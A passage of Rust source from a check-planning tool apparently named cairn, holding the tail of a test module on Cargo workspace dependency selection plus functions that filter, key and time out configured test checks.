        plan_checks(&map, &inputs, changed, "").pop().unwrap()
    }

    fn tree_workspace(members: &str) -> TreeFixture {
        TreeFixture::new()
            .file(
                "src-tauri/Cargo.toml",
                &format!(
                    "[workspace]\nmembers = {members}\n[package]\nname = \"app\"\n\
                     [dependencies]\ncore = {{ path = \"os/core\", package = \"cairn-core\" }}\n"
                ),
            )
            .file(
                "src-tauri/os/common/Cargo.toml",
                "[package]\nname = \"cairn-common\"\n",
            )
            .file(
                "src-tauri/os/core/Cargo.toml",
                "[package]\nname = \"cairn-core\"\n\
                 [dependencies]\ncairn-common = { path = \"../common\" }\n",
            )
            .file(
                "src-tauri/os/cmd/Cargo.toml",
                "[package]\nname = \"cairn-cmd\"\n\
                 [dev-dependencies]\ncairn-common = { path = \"../common\" }\n",
            )
    }

    const LISTED_MEMBERS: &str = r#"[".", "os/common", "os/core", "os/cmd"]"#;

    #[test]
    fn related_compile_proof_uses_only_direct_owners_and_certain_forward_edges() {
        let tree = tree_workspace(LISTED_MEMBERS)
            .file(
                "package.json",
                r#"{"scripts":{"test:rust":"bun run scripts/test-rust-nextest.ts related"}}"#,
            )
            .source("scripts/test-rust-nextest.ts", "runner")
            .source("src-tauri/os/common/src/lib.rs", "common")
            .source("src-tauri/os/core/src/lib.rs", "core")
            .source("src-tauri/os/cmd/src/lib.rs", "cmd");
        let checks = HashMap::from([(
            "rust-tests".to_string(),
            check("bun run test:rust {changedFiles}", Some(&["src-tauri/**"])),
        )]);
        let entries = tree.entries();
        let snapshot = crate::inputs::TreeSnapshot::new(Some(&entries), &tree);
        let inputs = ResolvedInputs::resolve(&checks, &HashMap::new(), &snapshot);
        let proof = |path| {
            let changed = [change(path, "modified")];
            let plan = plan_checks(&checks, &inputs, &changed, "").pop().unwrap();
            guaranteed_rust_compile(&plan, &checks["rust-tests"], &inputs, &changed, &snapshot)
                .unwrap()
                .crates
        };
        let common = "src-tauri/os/common/src/lib.rs";
        assert_eq!(proof(common), BTreeSet::from(["cairn-common".to_string()]));
        assert_eq!(
            proof("src-tauri/os/core/src/lib.rs"),
            BTreeSet::from(["cairn-common".to_string(), "cairn-core".to_string()])
        );
        assert_eq!(
            proof("src-tauri/os/cmd/src/lib.rs"),
            BTreeSet::from(["cairn-cmd".to_string(), "cairn-common".to_string()])
        );
    }

    #[test]
    fn targets_select_the_reverse_closure_of_the_tree_graph() {
        let c = check("cargo test {targets}", Some(&["src-tauri/**"]));
        let plan = plan_on_tree(
            c,
            &tree_workspace(LISTED_MEMBERS),
            &[change("src-tauri/os/common/src/lib.rs", "modified")],
        );
        assert_eq!(plan.scope, CheckScope::Partial);
        assert_eq!(
            plan.command,
            "cargo test -p app -p cairn-cmd -p cairn-common -p cairn-core"
        );
        assert!(plan.config_error.is_none());
    }

    #[test]
    fn targets_widen_to_the_whole_suite_where_the_tree_graph_cannot_answer() {
        let c = check("cargo test {targets}", None);
        let unowned = plan_on_tree(
            c.clone(),
            &tree_workspace(LISTED_MEMBERS),
            &[change("docs/x.md", "modified")],
        );
        let globbed = plan_on_tree(
            c,
            &tree_workspace(r#"[".", "os/*"]"#),
            &[change("src-tauri/os/common/src/lib.rs", "modified")],
        );
        for plan in [unowned, globbed] {
            assert_eq!(plan.scope, CheckScope::Full);
            assert_eq!(plan.command, "cargo test");
            assert!(plan.config_error.is_none());
        }
    }
}

use crate::cache::CheckResultCacheEntry;
use crate::check_identity::{ChangeBasis, CheckChange};
use cairn_common::wire_vocabulary::{platforms_admit, PlatformSpec};
use cairn_config::project_settings::{CheckPolicy, CheckWhen};
use std::collections::BTreeMap;

pub fn applicable_turn_end_checks(
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    changed: &[GraphFileChange],
    expected_toolchain: &str,
) -> Vec<CheckPlan> {
    turn_end_plans(
        plan_checks(checks, inputs, changed, expected_toolchain),
        checks,
    )
}

pub fn turn_end_plans(
    plans: Vec<CheckPlan>,
    checks: &HashMap<String, CheckCommand>,
) -> Vec<CheckPlan> {
    plans
        .into_iter()
        .filter(|plan| plan.applies)
        .filter(|plan| {
            checks
                .get(&plan.name)
                .is_some_and(|check| match check.when {
                    CheckWhen::Review => true,
                    CheckWhen::Write | CheckWhen::Handoff | CheckWhen::Batch | CheckWhen::Main => {
                        false
                    }
                })
        })
        .collect()
}

pub fn check_applies_to_gating_platform(check: &CheckCommand, platform: &str) -> bool {
    let platforms = crate::check_identity::verdict_platforms(check);
    let platform = PlatformSpec::of(platform);
    platforms.is_empty() || platforms_admit(&platforms, platform.os, platform.arch)
}

pub fn retain_gating_platform_plans(
    plans: &mut Vec<CheckPlan>,
    checks: &HashMap<String, CheckCommand>,
    platform: &str,
) {
    plans.retain(|plan| {
        checks
            .get(&plan.name)
            .is_some_and(|check| check_applies_to_gating_platform(check, platform))
    });
}

pub fn applicable_combined_tree_gate_checks(
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    changed: &[GraphFileChange],
    expected_toolchain: &str,
) -> Vec<CheckPlan> {
    applicable_turn_end_checks(checks, inputs, changed, expected_toolchain)
        .into_iter()
        .filter(|plan| {
            checks
                .get(&plan.name)
                .is_some_and(|check| check.policy == CheckPolicy::Gate)
        })
        .collect()
}

pub fn applicable_write_checks(
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    changed: &[GraphFileChange],
    expected_toolchain: &str,
) -> Vec<CheckPlan> {
    plan_checks(checks, inputs, changed, expected_toolchain)
        .into_iter()
        .filter(|plan| plan.applies)
        .filter(|plan| {
            checks
                .get(&plan.name)
                .is_some_and(|check| check.when == CheckWhen::Write)
        })
        .collect()
}

pub fn replan_one_check(
    name: &str,
    check: &CheckCommand,
    inputs: &ResolvedInputs,
    changed: &[GraphFileChange],
    expected_toolchain: &str,
) -> Option<CheckPlan> {
    let mut one = HashMap::new();
    one.insert(name.to_string(), check.clone());
    plan_checks(&one, inputs, changed, expected_toolchain)
        .into_iter()
        .next()
        .filter(|plan| plan.applies)
}

fn baseline_matches_current_contract(
    baseline: &CheckResultCacheEntry,
    baseline_entries: &[(String, String)],
    check: &CheckCommand,
    baseline_command: Option<&str>,
    baseline_selector: &InputSelector,
    platform: &str,
    toolchain: &str,
) -> bool {
    [Some(check.command.as_str()), baseline_command]
        .into_iter()
        .flatten()
        .any(|command| {
            check_result_key_for_executed_command(
                check,
                command,
                baseline_selector,
                Some(baseline_entries),
                &baseline.tree_hash,
                platform,
                toolchain,
                CheckChange::unknown(&baseline.check_name),
            ) == baseline.input_hash
        })
}

#[allow(clippy::too_many_arguments)]
pub fn baseline_delta_changed_files(
    latest: Option<&CheckResultCacheEntry>,
    baseline_entries: Option<&[(String, String)]>,
    current_entries: Option<&[(String, String)]>,
    check: &CheckCommand,
    baseline_command: Option<&str>,
    baseline_selector: &InputSelector,
    current_selector: &InputSelector,
    platform: &str,
    toolchain: &str,
    cumulative: &[GraphFileChange],
) -> Vec<GraphFileChange> {
    let Some(latest) = latest.filter(|row| row.passed) else {
        return cumulative.to_vec();
    };
    let (Some(baseline), Some(current)) = (baseline_entries, current_entries) else {
        return cumulative.to_vec();
    };
    if !baseline_matches_current_contract(
        latest,
        baseline,
        check,
        baseline_command,
        baseline_selector,
        platform,
        toolchain,
    ) {
        return cumulative.to_vec();
    }
    match diff_tree_entries_for_selector(baseline, current, current_selector) {
        delta if !delta.is_empty() => delta,
        _ => cumulative.to_vec(),
    }
}

fn diff_tree_entries_for_selector(
    baseline: &[(String, String)],
    current: &[(String, String)],
    selector: &InputSelector,
) -> Vec<GraphFileChange> {
    let baseline: BTreeMap<&str, &str> = baseline
        .iter()
        .filter(|(path, _)| selector.matches(path))
        .map(|(path, blob)| (path.as_str(), blob.as_str()))
        .collect();
    let current: BTreeMap<&str, &str> = current
        .iter()
        .filter(|(path, _)| selector.matches(path))
        .map(|(path, blob)| (path.as_str(), blob.as_str()))
        .collect();
    let paths: BTreeSet<&str> = baseline.keys().chain(current.keys()).copied().collect();
    let mut changes = Vec::new();
    for path in paths {
        let before = baseline.get(path);
        let after = current.get(path);
        if before == after {
            continue;
        }
        changes.push(GraphFileChange {
            path: path.to_string(),
            previous_path: None,
            status: match (before, after) {
                (None, Some(_)) => "added",
                (Some(_), None) => "deleted",
                (Some(_), Some(_)) => "modified",
                (None, None) => unreachable!(),
            }
            .to_string(),
            additions: 0,
            deletions: 0,
        });
    }
    changes
}

#[cfg(test)]
mod cadence_tests;

use crate::check_identity::{
    check_platform_identity, check_result_key_for_executed_command, check_toolchain_identity,
};
use std::path::Path;

pub fn related_check_command<'a>(check: &'a CheckCommand, plan: Option<&'a CheckPlan>) -> &'a str {
    plan.filter(|plan| {
        plan.applies && plan.scope == CheckScope::Partial && plan.config_error.is_none()
    })
    .map_or(check.command.as_str(), |plan| plan.command.as_str())
}

#[allow(clippy::too_many_arguments)]
pub fn manual_check_plan(
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    entries: Option<&[(String, String)]>,
    tree_hash: &str,
    check_name: &str,
    repo_root: &Path,
    basis: ChangeBasis<'_>,
    related: Option<&[GraphFileChange]>,
) -> Result<(CheckPlan, String), String> {
    let check = checks
        .get(check_name)
        .ok_or_else(|| format!("configured check {check_name:?} was not found"))?;
    let one = HashMap::from([(check_name.to_string(), check.clone())]);
    let expected_toolchain = crate::check_identity::expected_planning_toolchain(&one, repo_root);
    let related = related
        .filter(|changed| !changed.is_empty())
        .and_then(|changed| plan_checks(&one, inputs, changed, &expected_toolchain).pop());
    if related.as_ref().is_some_and(|plan| !plan.applies) {
        return Err(not_applicable_to_change(check_name));
    }
    let answers_review_lane = related.is_some();
    let plan = match related {
        Some(plan) => plan,
        None => resolve_full_tree_plans(plan_checks(&one, inputs, &[], &expected_toolchain), &one)
            .pop()
            .ok_or_else(|| format!("configured check {check_name:?} could not be planned"))?,
    };
    if let Some(error) = plan.config_error.as_deref() {
        return Err(format!(
            "configured check {check_name:?} is unrunnable: {error}"
        ));
    }
    let command = if answers_review_lane {
        related_check_command(check, Some(&plan))
    } else {
        &plan.command
    };
    let key = check_result_key_for_executed_command(
        check,
        command,
        inputs.for_check(check_name),
        entries,
        tree_hash,
        &check_platform_identity(),
        check_toolchain_identity(),
        CheckChange {
            name: check_name,
            basis,
        },
    );
    Ok((plan, key))
}

pub fn not_applicable_to_change(check_name: &str) -> String {
    format!(
        "no tests selected: this change touches none of {check_name}'s inputs, so the check \
         does not apply to it (its review lane skips it too). Nothing ran and nothing was \
         recorded. To run the whole suite anyway, file the request with selection:\"full\" \
         (`cairn check run {check_name} --full`)."
    )
}

#[allow(clippy::too_many_arguments)]
pub fn key_review_tree_plans(
    plans: Vec<CheckPlan>,
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    tree_entries: &[(String, String)],
    tree_hash: &str,
    platform: &str,
    toolchain: &str,
    basis: ChangeBasis<'_>,
) -> Vec<(CheckPlan, String)> {
    plans
        .into_iter()
        .map(|plan| {
            let configured = checks
                .get(&plan.name)
                .expect("planned check must retain its configured definition");
            let key = check_result_key_for_executed_command(
                configured,
                &plan.command,
                inputs.for_check(&plan.name),
                Some(tree_entries),
                tree_hash,
                platform,
                toolchain,
                CheckChange {
                    name: &plan.name,
                    basis,
                },
            );
            (plan, key)
        })
        .collect()
}

pub const DEFAULT_REVIEW_CHECK_TIMEOUT_MS: u32 = 1_800_000;
const MAX_CHECK_TIMEOUT_MS: u32 = 3_600_000;

pub fn resolve_check_timeout_ms(check: Option<&CheckCommand>, default_ms: u32) -> u32 {
    match check.and_then(|c| c.timeout) {
        Some(secs) => secs.saturating_mul(1000).min(MAX_CHECK_TIMEOUT_MS),
        None => default_ms,
    }
}

pub fn observed_verdict_environment_hash(
    plan: &CheckPlan,
    declared: Option<String>,
    toolchain_fingerprint: Option<&str>,
) -> Option<String> {
    declared.map(|declared| {
        let measured = cairn_checkenv::runtime_versions(
            plan.verdict_runtime
                .iter()
                .map(|(instrument, _)| instrument.as_str()),
            toolchain_fingerprint,
        );
        cairn_checkenv::verdict_environment_with_runtime(&declared, &measured)
    })
}

pub fn resolve_full_tree_plans(
    plans: Vec<CheckPlan>,
    checks: &HashMap<String, CheckCommand>,
) -> Vec<CheckPlan> {
    plans
        .into_iter()
        .map(|mut plan| {
            let configured = checks
                .get(&plan.name)
                .expect("planned check must retain its configured definition");
            match whole_suite_command(configured) {
                Ok(command) => {
                    plan.command = command;
                    plan.scope = CheckScope::Full;
                    plan.memory_class = cairn_fleet::check_declaration::MemoryClass::Heavy;
                }
                Err(error) => {
                    plan.config_error = Some(format!(
                        "check {:?} cannot resolve a whole-suite command: {error}",
                        plan.name
                    ));
                }
            }
            plan
        })
        .collect()
}

pub fn effective_verdict_environment_hash(
    plan: &CheckPlan,
    effective_env: &[(String, String)],
) -> String {
    let declared =
        cairn_checkenv::verdict_environment_hash(plan.verdict_environment_names.clone(), |name| {
            effective_env
                .iter()
                .rev()
                .find(|(key, _)| key == name)
                .map(|(_, value)| value.clone())
                .or_else(|| std::env::var(name).ok())
        });
    cairn_checkenv::verdict_environment_with_runtime(&declared, &plan.verdict_runtime)
}
